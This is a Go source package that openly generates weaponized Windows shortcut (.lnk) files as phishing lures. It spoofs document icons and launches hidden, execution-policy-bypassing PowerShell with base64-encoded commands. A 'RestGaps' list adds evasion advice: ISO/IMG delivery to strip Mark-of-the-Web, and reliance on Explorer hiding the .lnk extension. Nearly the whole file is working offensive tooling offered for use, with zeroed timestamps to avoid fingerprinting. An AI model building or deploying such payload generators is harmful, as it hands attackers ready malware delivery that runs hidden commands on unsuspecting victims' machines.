// Package lnkweapon builds weaponized Windows Shell Link (.lnk) files in pure Go
// (no COM, no Windows host required) per MS-SHLLINK.
//
// A .lnk is a classic initial-access lure (T1204.002 User Execution: Malicious
// File): it renders with an operator-chosen icon (e.g. a PDF / folder / Word
// glyph) but on double-click launches an arbitrary interpreter — typically
// powershell.exe / cmd.exe with a hidden window running the operator's command.
// Placed in a Startup folder it is also T1547.009 (Shortcut Modification).
//
// The link target is expressed through a LinkInfo structure (LocalBasePath) —
// no LinkTargetIDList (PIDL) is emitted, which keeps the file small and
// deterministic while still resolving in Explorer. StringData carries the
// command-line arguments, working directory, icon location and description.
//
// This is an operator-side (controller) capability: it produces a payload; the
// execution only fires when a victim double-clicks it.
package lnkweapon

import (
	"bytes"
	"encoding/base64"
	"encoding/binary"
	"errors"
	"strings"
	"unicode/utf16"
)

// LinkCLSID {00021401-0000-0000-C000-000000000046} in little-endian wire order.
var linkCLSID = []byte{
	0x01, 0x14, 0x02, 0x00, 0x00, 0x00, 0x00, 0x00,
	0xC0, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x46,
}

// LinkFlags (MS-SHLLINK 2.1.1).
const (
	flagHasLinkInfo   = 0x00000002
	flagHasName       = 0x00000004 // NAME_STRING (description)
	flagHasWorkingDir = 0x00000010
	flagHasArguments  = 0x00000020
	flagHasIconLoc    = 0x00000040
	flagIsUnicode     = 0x00000080
)

// ShowCommand values.
const (
	swShowNormal      = 0x00000001
	swShowMinNoActive = 0x00000007 // launch without a visible/active window
)

// Options configures a weaponization run.
type Options struct {
	// Target is the executable the shortcut launches. Default cmd.exe.
	Target string
	// Args is the command line handed to Target.
	Args string
	// WorkingDir for the launched process (optional).
	WorkingDir string
	// IconPath is where the DISPLAYED icon is taken from (a benign-looking
	// binary/DLL). Default %SystemRoot%\System32\shell32.dll.
	IconPath string
	// IconIndex within IconPath.
	IconIndex int32
	// Description is the tooltip / NAME_STRING (optional).
	Description string
	// Hidden launches with SW_SHOWMINNOACTIVE (no visible window).
	Hidden bool
	// Filename suggests a download name.
	Filename string

	// PSCommand, if set, is a convenience: Target/Args are DERIVED to run the
	// command through powershell (Target := powershell.exe). When Encode is set
	// the command is UTF-16LE base64-encoded and passed via -EncodedCommand.
	PSCommand string
	Encode    bool
}

const (
	defaultTarget = `C:\Windows\System32\cmd.exe`
	defaultPS     = `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`
	defaultIcon   = `C:\Windows\System32\shell32.dll`
)

func (o *Options) normalize() error {
	if strings.TrimSpace(o.PSCommand) != "" {
		o.Target = defaultPS
		enc := strings.TrimSpace(o.PSCommand)
		if o.Encode {
			o.Args = "-NoP -W Hidden -Ep Bypass -EncodedCommand " + encodePS(enc)
		} else {
			o.Args = "-NoP -W Hidden -Ep Bypass -C \"" + enc + "\""
		}
		o.Hidden = true
	}
	if strings.TrimSpace(o.Target) == "" {
		o.Target = defaultTarget
	}
	if strings.TrimSpace(o.IconPath) == "" {
		o.IconPath = defaultIcon
	}
	// A shortcut must at least know what it launches.
	if strings.TrimSpace(o.Target) == "" {
		return errors.New("no target executable")
	}
	return nil
}

// encodePS produces the UTF-16LE base64 form PowerShell -EncodedCommand expects.
func encodePS(cmd string) string {
	u := utf16.Encode([]rune(cmd))
	b := make([]byte, len(u)*2)
	for i, r := range u {
		binary.LittleEndian.PutUint16(b[i*2:], r)
	}
	return base64.StdEncoding.EncodeToString(b)
}

// ResolveFilename suggests a download name for the produced shortcut, honoring
// an explicit Options.Filename and forcing a .lnk suffix.
func (o *Options) ResolveFilename() string {
	if f := strings.TrimSpace(o.Filename); f != "" {
		if !strings.HasSuffix(strings.ToLower(f), ".lnk") {
			f += ".lnk"
		}
		return f
	}
	return "document.lnk"
}

// Summary is a one-line human description of what the shortcut launches.
func (o *Options) Summary() string {
	t := o.Target
	if o.Args != "" {
		t += " " + o.Args
	}
	return t
}

// Techniques are the ATT&CK IDs this capability maps to.
func Techniques() []string {
	return []string{"T1204.002", "T1547.009", "T1059.001"}
}

// RestGaps is the honesty surface: what this does NOT do.
func RestGaps() []string {
	return []string{
		"No LinkTargetIDList (PIDL) is emitted — the target resolves via LinkInfo LocalBasePath, which Explorer honors; a few hardened/AppLocker setups that key on a full IDList may not.",
		"The .lnk still carries a Mark-of-the-Web when downloaded from the internet; SmartScreen may warn. Deliver inside a container (ISO/IMG) or trusted zone to strip MOTW.",
		"Icon spoofing shows the icon of IconPath; it does NOT change the file's .lnk extension. Explorer hides the .lnk suffix by default, but 'show extensions' reveals it.",
		"PSCommand convenience uses powershell.exe with -W Hidden; on hosts with PowerShell logging / ConstrainedLanguage / EDR AMSI the command is still visible/blockable.",
		"Timestamps are zeroed (no host fingerprint); some forensic tooling flags all-zero MAC times as suspicious.",
	}
}

// Generate builds the .lnk bytes.
func Generate(o Options) ([]byte, error) {
	if err := o.normalize(); err != nil {
		return nil, err
	}
	var buf bytes.Buffer

	// ── ShellLinkHeader (76 bytes) ──────────────────────────────────────
	flags := uint32(flagHasLinkInfo | flagHasArguments | flagHasIconLoc | flagIsUnicode)
	if strings.TrimSpace(o.WorkingDir) != "" {
		flags |= flagHasWorkingDir
	}
	if strings.TrimSpace(o.Description) != "" {
		flags |= flagHasName
	}
	show := uint32(swShowNormal)
	if o.Hidden {
		show = swShowMinNoActive
	}

	le := binary.LittleEndian
	tmp4 := make([]byte, 4)

	le.PutUint32(tmp4, 0x0000004C) // HeaderSize
	buf.Write(tmp4)
	buf.Write(linkCLSID)
	le.PutUint32(tmp4, flags)
	buf.Write(tmp4)
	le.PutUint32(tmp4, 0x00000020) // FileAttributes = FILE_ATTRIBUTE_ARCHIVE
	buf.Write(tmp4)
	buf.Write(make([]byte, 8)) // CreationTime
	buf.Write(make([]byte, 8)) // AccessTime
	buf.Write(make([]byte, 8)) // WriteTime
	le.PutUint32(tmp4, 0)      // FileSize
	buf.Write(tmp4)
	le.PutUint32(tmp4, uint32(o.IconIndex)) // IconIndex
	buf.Write(tmp4)
	le.PutUint32(tmp4, show) // ShowCommand
	buf.Write(tmp4)
	buf.Write([]byte{0x00, 0x00}) // HotKey (2)
	buf.Write(make([]byte, 2))    // Reserved1
	buf.Write(make([]byte, 4))    // Reserved2
	buf.Write(make([]byte, 4))    // Reserved3

	// ── LinkInfo (VolumeID + LocalBasePath, ANSI) ───────────────────────
	buf.Write(buildLinkInfo(o.Target))

	// ── StringData (all Unicode: 2-byte count + UTF-16LE, no terminator) ─
	if flags&flagHasName != 0 {
		writeUnicodeString(&buf, o.Description)
	}
	if flags&flagHasWorkingDir != 0 {
		writeUnicodeString(&buf, o.WorkingDir)
	}
	if flags&flagHasArguments != 0 {
		writeUnicodeString(&buf, o.Args)
	}
	if flags&flagHasIconLoc != 0 {
		writeUnicodeString(&buf, o.IconPath)
	}

	// ── EXTRA_DATA terminator ───────────────────────────────────────────
	buf.Write(make([]byte, 4))

	return buf.Bytes(), nil
}

// buildLinkInfo constructs a LinkInfo with a VolumeID (fixed drive) and an ANSI
// LocalBasePath pointing at the target executable.
func buildLinkInfo(target string) []byte {
	le := binary.LittleEndian
	basePath := append([]byte(target), 0x00) // null-terminated ANSI

	// VolumeID: size(4) + driveType(4) + serial(4) + labelOffset(4) + label(1)
	volLabel := []byte{0x00}
	volSize := 4 + 4 + 4 + 4 + len(volLabel)
	vol := make([]byte, 0, volSize)
	b4 := make([]byte, 4)
	le.PutUint32(b4, uint32(volSize))
	vol = append(vol, b4...)
	le.PutUint32(b4, 0x00000003) // DRIVE_FIXED
	vol = append(vol, b4...)
	le.PutUint32(b4, 0x1A2B3C4D) // arbitrary serial
	vol = append(vol, b4...)
	le.PutUint32(b4, 0x00000010) // VolumeLabelOffset (right after the 16-byte fixed part)
	vol = append(vol, b4...)
	vol = append(vol, volLabel...)

	const headerSize = 0x0000001C // 28: 7 fixed uint32 fields, no optional offsets
	volumeIDOffset := headerSize
	localBasePathOffset := volumeIDOffset + len(vol)
	commonPathSuffixOffset := localBasePathOffset + len(basePath)
	total := commonPathSuffixOffset + 1 // + CommonPathSuffix (single null)

	out := make([]byte, 0, total)
	le.PutUint32(b4, uint32(total))
	out = append(out, b4...)
	le.PutUint32(b4, headerSize)
	out = append(out, b4...)
	le.PutUint32(b4, 0x00000001) // VolumeIDAndLocalBasePath
	out = append(out, b4...)
	le.PutUint32(b4, uint32(volumeIDOffset))
	out = append(out, b4...)
	le.PutUint32(b4, uint32(localBasePathOffset))
	out = append(out, b4...)
	le.PutUint32(b4, 0) // CommonNetworkRelativeLinkOffset (none)
	out = append(out, b4...)
	le.PutUint32(b4, uint32(commonPathSuffixOffset))
	out = append(out, b4...)
	out = append(out, vol...)
	out = append(out, basePath...)
	out = append(out, 0x00) // CommonPathSuffix
	return out
}

// writeUnicodeString writes a StringData entry: CountCharacters (uint16, number
// of UTF-16 code units, NOT bytes) followed by the UTF-16LE characters.
func writeUnicodeString(buf *bytes.Buffer, s string) {
	u := utf16.Encode([]rune(s))
	var c [2]byte
	binary.LittleEndian.PutUint16(c[:], uint16(len(u)))
	buf.Write(c[:])
	b := make([]byte, 2)
	for _, r := range u {
		binary.LittleEndian.PutUint16(b, r)
		buf.Write(b)
	}
}
